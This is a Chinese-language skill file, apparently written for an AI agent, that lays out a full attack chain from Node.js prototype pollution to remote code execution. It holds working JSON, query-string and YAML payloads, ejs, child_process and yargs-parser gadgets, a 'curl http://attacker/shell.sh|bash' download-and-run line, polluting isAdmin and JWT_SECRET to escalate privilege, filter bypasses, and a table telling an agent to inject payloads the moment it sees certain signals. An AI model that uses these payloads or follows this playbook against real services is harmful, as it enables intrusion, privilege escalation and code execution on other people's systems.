---
skill: prototype-pollution-to-rce-chain
name: prototype-pollution-to-rce-chain
description: Prototype Pollution→RCE完整链 v1.0 — PP注入点发现(merge/clone/deepExtend/对象属性可控)+7种注入场景速查+常见Gadget(child_process/ejs/undefsafe/lodash)+PP→isAdmin绕过→管理功能→PP→RCE完整gadget链+Node.js服务端检测工具+自动触发信号表
metadata:
  type: project
  originSessionId: audit-2026-06-chain
---

# Prototype-Pollution-to-RCE v1.0 — Prototype Pollution→RCE完整链

## 触发条件
- Node.js/Express/Koa/Next.js后端
- JSON body merge/clone/assign处理用户输入
- URL query参数(qs库默认) → `?a[__proto__][x]=y`
- TOML/YAML/JSON5配置文件解析
- 对象路径赋值: lodash.set/_.set/deepAssign
- 模板引擎渲染(ejs/pug/handlebars/nunjucks)
- 任何深拷贝函数: JSON.parse(JSON.stringify())之外的自定义深拷贝

## 核心攻击模型

```
[PP注入点发现] → [污染验证] → [Gadget匹配] → [RCE/提权]
     ↑              ↑             ↑             ↑
  7种注入       验证方式        5大类gadget  最终目标
```

---

## 一、PP注入点发现 (7种场景速查)

### 1.1 JSON body merge (最常见的入口)
```json
// 场景: POST/PUT/PATCH JSON body → 服务端merge到配置对象
// 测试 payload:
{"__proto__": {"polluted": "yes"}}

// 或:
{"constructor": {"prototype": {"polluted": "yes"}}}

// 变体: 不在根级别, 在嵌套对象中
{"user": {"name": "test", "__proto__": {"isAdmin": true}}}

// 验证: 后续请求任意JSON响应是否多出polluted字段
```

### 1.2 URL query参数 (qs库 — 默认开启)
```bash
# qs库默认允许__proto__冒泡
# Node.js express默认使用qs解析query
?__proto__[polluted]=true
?a[__proto__][polluted]=true
?a[constructor][prototype][polluted]=true

# 多层嵌套
?a[b][c][__proto__][polluted]=true

# 验证: 后续GET请求响应是否含polluted字段
curl "https://example.com/api/search?__proto__[polluted]=yes"
curl "https://example.com/api/status"  # 看响应是否有polluted
```

### 1.3 深拷贝/克隆函数
```javascript
// 常见缺陷深拷贝实现:
function deepClone(obj) {
  if (typeof obj !== 'object') return obj;
  let clone = Array.isArray(obj) ? [] : {};
  for (let key in obj) {
    if (obj.hasOwnProperty(key)) {
      clone[key] = deepClone(obj[key]);  // 未过滤__proto__!
    }
  }
  return clone;
}

// 脆弱库: lodash.cloneDeep (< 4.17.11)
//          jQuery.extend(true, ...) (< 3.4.0)
//          $.extend(true, {}, userInput)
```

### 1.4 对象路径赋值 (lodash.set / _.set)
```javascript
// lodash.set(path, value) 不检查path是否为__proto__
// 攻击:
_.set(configObj, '__proto__.isAdmin', true)

// 场景: 前端传路径字符串到后端, 后端用lodash.set赋值
// 用户输入的"path":"__proto__.shell","value":"node"
// → 后端: lodash.set(obj, path, value) → PP!

// 类似: _.setWith, _.update, _.updateWith, _.assocPath
```

### 1.5 Object.assign 直接合并
```javascript
// 直接合并用户输入到目标对象
Object.assign(config, req.body);  // 危险!
Object.assign({}, req.body);      // 危险! 返回的新对象原型被污染

// 安全做法: JSON.parse(JSON.stringify(req.body)) 先去除__proto__
```

### 1.6 TOML/YAML/YML/JSON5解析
```toml
# TOML示例: __proto__ 键名不被过滤
[__proto__]
polluted = true
isAdmin = true

# YAML示例
__proto__:
  polluted: true

# JSON5: 支持键名不加引号
{__proto__: {polluted: true}}
```

### 1.7 multipart/form-data 嵌套JSON
```bash
# form-data中嵌套JSON字符串, 后端解析后merge到对象
Content-Type: multipart/form-data; boundary=xxx

--xxx
Content-Disposition: form-data; name="data"

{"__proto__": {"isAdmin": true}}
--xxx
```

---

## 二、污染验证 (5种方法)

### 2.1 属性存在性验证 (最简单)
```bash
# 发送污染payload后, 再发一个普通请求看是否有额外属性
curl -X POST "https://example.com/api/user" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","__proto__":{"testProp":"pollutedYes"}}'

curl "https://example.com/api/status"
# 正常响应: {"status":"ok","users":100}
# 污染成功: {"status":"ok","users":100,"testProp":"pollutedYes"}
```

### 2.2 行为变化验证 (间接证明)
```bash
# 污染isAdmin后访问管理功能
curl -b "session=xxx" "https://example.com/api/admin/users"
# 之前 403 → 污染后 200 → isAdmin污染成功

# 污染bypassValidation后上传php文件
curl -F "file=@shell.php" "https://example.com/api/upload"
# 之前 400 (不允许php) → 污染后 200 → 校验绕过
```

### 2.3 DoS验证 (toString/valueOf污染)
```javascript
// 污染toString → 所有字符串操作都会报错
{"__proto__": {"toString": {}}}
// 服务器500 → PP确认

// 注意: 这种方式会中断服务, 慎用(用完需恢复)
```

### 2.4 配置属性验证
```javascript
// 污染debug模式 → 错误信息更详细
{"__proto__": {"NODE_ENV": "development", "debug": "true"}}
// 后续请求报错会泄露堆栈

// 污染session配置
{"__proto__": {"session": {"secret": "knownSecret"}}}
```

### 2.5 OOB验证 (无回显场景)
```bash
# 结合OOB gadget: 在child_process.spawn中注入
# 污染options.shell → 命令执行 → DNS外带
{"__proto__": {"shell": "node", "shellFlag": "-e 'require(\"child_process\").exec(\"nslookup example.com\")'"}}

# 看dnslog是否有回显
```

---

## 三、RCE Gadget链全矩阵 (5类)

### 3.1 child_process.spawn/exec (最直接)
```javascript
// 原理: Node.js child_process.spawn() 读取 options.shell
// 污染 Object.prototype.shell → spawn自动使用

// 链: PP → options.shell → RCE
// Payload:
{"__proto__": {
  "shell": "node",
  "shellFlag": "-e 'require(\"child_process\").execSync(\"curl http://attacker/shell.sh|bash\")'"
}}

// 触发条件: 后续任何调用child_process.spawn/exec的请求
// 如: 导出功能/文件转换/代码编译/图片处理

// 检测: 看服务端是否会触发定时任务/反连/延迟
```

### 3.2 ejs模板引擎 (2000+万个项目使用)
```javascript
// ejs.render() 使用时检查 options 对象的 prototype
// 需要: ejs + PP入口

// Payload:
{"__proto__": {
  "opts": {
    "outputFunctionName": "x;process.mainModule.require('child_process').execSync('calc');x"
  }
}}

// 或:
{"__proto__": {
  "settings": {
    "view options": {
      "client": true,
      "escapeFunction": "x;process.mainModule.require('child_process').execSync('id');x"
    }
  }
}}

// 触发: 任何模板渲染操作(render/renderFile)
// 场景: API渲染错误页面/邮件模板/报表导出

// 更通用的ejs链 (CVE-2022-29078)
{"__proto__": {"outputFunctionName": "a;process.mainModule.require('child_process').execSync('id');//"}}
```

### 3.3 undefsafe (npm 1500万周下载)
```javascript
// undefsafe(lodash.set替代品) — 不检查__proto__
var unsafe = require('undefsafe');
unsafe(obj, '__proto__.shell', 'node');

// 触发: 后续使用child_process.spawn
// Payload: 同上shell/shellFlag
```

### 3.4 lodash (经典)
```javascript
// lodash.merge (CVE-2018-3721, CVE-2020-8203)
// lodash.defaultsDeep
// lodash.set

// Payload:
{"__proto__": {"isAdmin": true}}
// 配合其他gadget实现RCE
```

### 3.5 其他知名Gadget
```javascript
// yargs-parser (CVE-2020-7608)
{"__proto__": {"argv": ["node", "-e", "require('child_process').execSync('id')"]}}

// flat (lodash.flatten替代品)
// extend (CVE-2019-10743)

// handlebars (模板注入形式)
// 污染 helper/proto属性 → 注入Handlebars.SafeString → RCE

// pac-resolver (CVE-2023-26136)
// 污染Object.prototype → RCE直接

// minimist (CVE-2021-44906)
// 污染Object.prototype.default

// node-serialize (直接反序列化)
{"__proto__": {"rce": "require('child_process').execSync('id')"}}

// vm2沙箱逃逸 (CVE-2023-29017)
// PP → 沙箱属性覆盖 → 逃逸到主进程RCE

// convict (配置验证库)
{"__proto__": {"env": {"PROPAGATE": {"format": "*", "default": null}}}}
```

---

## 四、PP→isAdmin绕过→管理功能访问链

### 4.1 直接污染权限属性
```bash
# 最常用: 污染isAdmin/role/admin权限判断
POST /api/register
{"username":"hack","__proto__":{"isAdmin":true}}

# 或对登录API
POST /api/login
{"__proto__":{"role":"admin","isAdmin":true}}

# 验证: 查看返回JWT/Token是否包含admin角色
```

### 4.2 污染绕过校验
```bash
# bypassValidation/bypassAuth
{"__proto__":{"bypassValidation":true}}

# 上传任意文件
POST /api/upload
{"__proto__":{"bypassValidation":true},"file":"shell.jsp"}

# 跳过参数白名单
{"__proto__":{"allowedParams":["*"]}}
```

### 4.3 配置覆盖
```bash
# 污染NODE_ENV
{"__proto__":{"NODE_ENV":"development"}}
# → 错误页泄露堆栈 → 获取更多信息

# 污染JWT_SECRET
{"__proto__":{"JWT_SECRET":"known"}}
# → 伪造任意Token → 以admin身份访问
```

### 4.4 isAdmin链 → 管理功能发现 → 二次利用
```bash
# Step 1: PP污染 isAdmin=true
POST /api/user/update
{"__proto__": {"isAdmin": true}}

# Step 2: 刷新页面/重新请求 → 看到管理菜单
# 管理菜单中的功能: user管理/配置管理/日志查看/系统命令

# Step 3: 从管理功能中提取:
#   - 系统命令执行(后台执行命令)
#   - 文件管理(任意上传/下载)
#   - 数据库管理(任意SQL)
#   - 配置项(含更多凭据)

# Step 4: 通过管理功能实现RCE/数据窃取
```

---

## 五、PP→RCE完整攻击链 (4条)

### 链1: JSON merge → ejs模板渲染 → RCE
```
入口: POST JSON body → 服务端merge到配置对象
  1. 注入: {"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');x"}}
  2. 触发: 发任意请求让服务端render一个页面(如错误页/邮件/报表)
  3. 验证: 响应body含执行结果 "uid=1000..."
  4. 扩大: 反弹shell → 主机信息收集 → 凭据提取
工具: curl, Burp Repeater
检测: 先用 {"__proto__":{"testProp":"yes"}} 验证PP存在 → 再上ejs gadget
```

### 链2: URL query → child_process.spawn → RCE
```
入口: ?__proto__[shell]=node&__proto__[shellFlag]=-e 'PAYLOAD'
  1. 注入URL参数: ?__proto__[shell]=node&__proto__[shellFlag]=-e%20%27...%27
  2. 触发: 访问除静态资源外的任意页面(触发express/koa路由)
  3. 验证: 服务端OOB回显(dnslog/curl http://callback)
  4. 注意: 某些框架只在特定路由触发spawn,需要测多个端点
工具: curl, example.com, Burp
检测: 先 ?__proto__[test]=1 → 验证PP存在 → 再上spawn链
```

### 链3: lodash.set → 配置注入 → isAdmin → 后台功能 → RCE
```
入口: 对象路径赋值API(如配置更新)
  1. 发现对象路径赋值: api/setting?path=xxx&value=xxx
  2. 注入 path=__proto__.isAdmin&value=true
  3. 刷新页面看是否获得管理员权限
  4. 后台找到命令执行/文件上传功能 → RCE
工具: Burp, browser DevTools
检测: 搜索路径赋值场景(lodash.set/_.set/setPath/assocPath)
```

### 链4: YAML解析 → 全属性覆盖 → 任意gadget链
```
入口: YAML配置文件上传/TOML解析
  1. 上传含__proto__的YAML:
     __proto__:
       shell: node
       shellFlag: -e 'require("child_process").execSync("id")'
  2. 触发后续spawn调用
  3. RCE确认
工具: curl, YAML编辑器
检测: 发现YAML/TOML/JSON5解析入口 → 立即注入__proto__探测
```

---

## 六、服务端检测工具

### 6.1 PPFuzz (自动化扫描)
```bash
npm install -g ppfuzz
ppfuzz -u https://example.com/api -m POST -H "Content-Type: application/json"
ppfuzz -u https://example.com/api -m GET  # URL参数模式
```

### 6.2 Server-Side Prototype Pollution Scanner (Burp插件)
```bash
Burp → Extender → BApp Store → "Server-Side Prototype Pollution Scanner"
自动检测所有JSON输入点和URL参数
```

### 6.3 手动检测流程
```bash
# 对每个JSON/query输入点执行:

# Phase 1: 基线测试 (验证PP存在)
{"__proto__":{"pptest":"yes"}}
{"constructor":{"prototype":{"pptest":"yes"}}}
?__proto__[pptest]=yes
?a[__proto__][pptest]=yes

# Phase 2: 验证 (看后续请求是否受污染)
curl "https://example.com/api/any" | grep pptest

# Phase 3: 提权测试
{"__proto__":{"isAdmin":true}}
{"__proto__":{"role":"admin"}}

# Phase 4: RCE gadget测试 (按目标框架选择)
# 框架已知→选对应gadget
# 框架未知→先试通用child_process链
```

### 6.4 常用Node.js框架PP特征

| 框架 | PP易感点 | 最佳Gadget |
|------|---------|-----------|
| Express | body-parser JSON + qs query | child_process.spawn |
| Koa | koa-body JSON + query解析 | ejs模板渲染 |
| Next.js | API routes + getServerSideProps | ejs/shell链 |
| Nest.js | class-transformer管道 | lodash.merge |
| Fastify | JSON body | 自定义gadget |
| Strapi | 配置merge(CVE-2023-22621) | ejs/child_process |
| Egg.js | config merge | lodash链 |
| ThinkJS | JSON解析 | 通用链 |

---

## 七、自动触发信号表

| 信号 | 判定 | 下一步动作 | 优先级 |
|------|------|-----------|--------|
| JSON API + Node.js (Server: express/koa) | **PP高风险** | 所有JSON输入点注入__proto__检测 | T-0 |
| URL参数含对象语法(?a[x]=y) | **qs库概率高** | 注入?__proto__[polluted]=yes检测 | T-0 |
| POST body merge到对象 | **PP极高概率** | {"__proto__":{"test":"yes"}} → 验证 | T-0 |
| package.json含 lodash/qs/merge/assign | **PP易感依赖** | 版本检测 → CVE匹配 | P0 |
| .env含 NODE_ENV/EXPRESS_PORT | **Node.js确认** | 升级PP优先级 | P0 |
| 响应含 "X-Powered-By: Express" | **Express确认** | qs库query解析 → URL模式PP | T-0 |
| 错误页含 /node_modules/ | **Node.js确认** | 搜索依赖版本 → 已知gadget | P0 |
| 文件上传+Node.js | **合并到配置?** | 上传YAML/JSON5/TOML探测PP | P0 |
| API路径含"/api/config" | **配置merge确认** | 测试各输入点PP | T-0 |
| pug/hbs/ejs/jade模板后缀 | **模板引擎确认** | ejs RCE gadget链 | P0 |
| body-parser JSON content-type | **body解析确认** | 所有POST JSON body测试PP | T-0 |
| ToDesktop/electron-builder | **Electron PP** | 打开DevTools测__proto__ | P0 |
| admin功能无鉴权 | **可能PP→isAdmin直接用** | 直接污染isAdmin试试 | P0 |

---

## 八、绕过技巧

### 8.1 __proto__关键字被过滤
```javascript
// 改用 constructor.prototype
{"constructor":{"prototype":{"isAdmin":true}}}

// 混合
{"user": {"__proto__": {"isAdmin": true}}}

// 多次嵌套
{"a": {"b": {"__proto__": {"isAdmin": true}}}}

// JSON5格式 (键名不加引号, 但__proto__会是实际属性设置)
```

### 8.2 JSON深层过滤绕过
```javascript
// 如果根层`__proto__`被显式过滤
// 尝试嵌套路径:

// 数组索引方式
{"a": [{"__proto__": {"polluted": true}}]}

// 多层对象
{"a": {"b": {"c": {"__proto__": {"polluted": true}}}}}
```

### 8.3 Content-Type切换绕过
```bash
# 切换Content-Type触发不同解析器
Content-Type: application/json         → JSON解析器
Content-Type: application/xml          → XML解析器 (可能不同)
Content-Type: application/x-www-form-urlencoded → 键值对解析
Content-Type: multipart/form-data      → form-data解析
```

---

**Why:** 现有PP skill(CVE/检测/基础gadget)已经覆盖单点利用, 但缺少**完整的链式攻击思维**: PP→isAdmin绕过→管理功能发现→RCE的全流程, 以及多个输入点在真实渗透中的优先级排序。审计发现PP测试经常止步于"检测到PP"但未深入到RCE或提权。

**How to apply:**
1. 发现Node.js + JSON/query API → 立即执行"六、手动检测流程" Phase 1→4
2. PP确认存在 → 查"三、RCE Gadget链"按目标框架选链
3. 无法直接RCE → 先走"四、isAdmin绕过" → 进入管理功能 → 二次RCE
4. 配合 [[prototype-pollution-rce-skill]] (基础检测) 和 [[cross-skill-chain-trigger]] 链9

Related: [[pentest-complete-master]], [[vulnerability-chaining-master]], [[chain-attack-templates]], [[cross-skill-chain-trigger]], [[prototype-pollution-rce-skill]], [[prototype-pollution-rce-skill]]
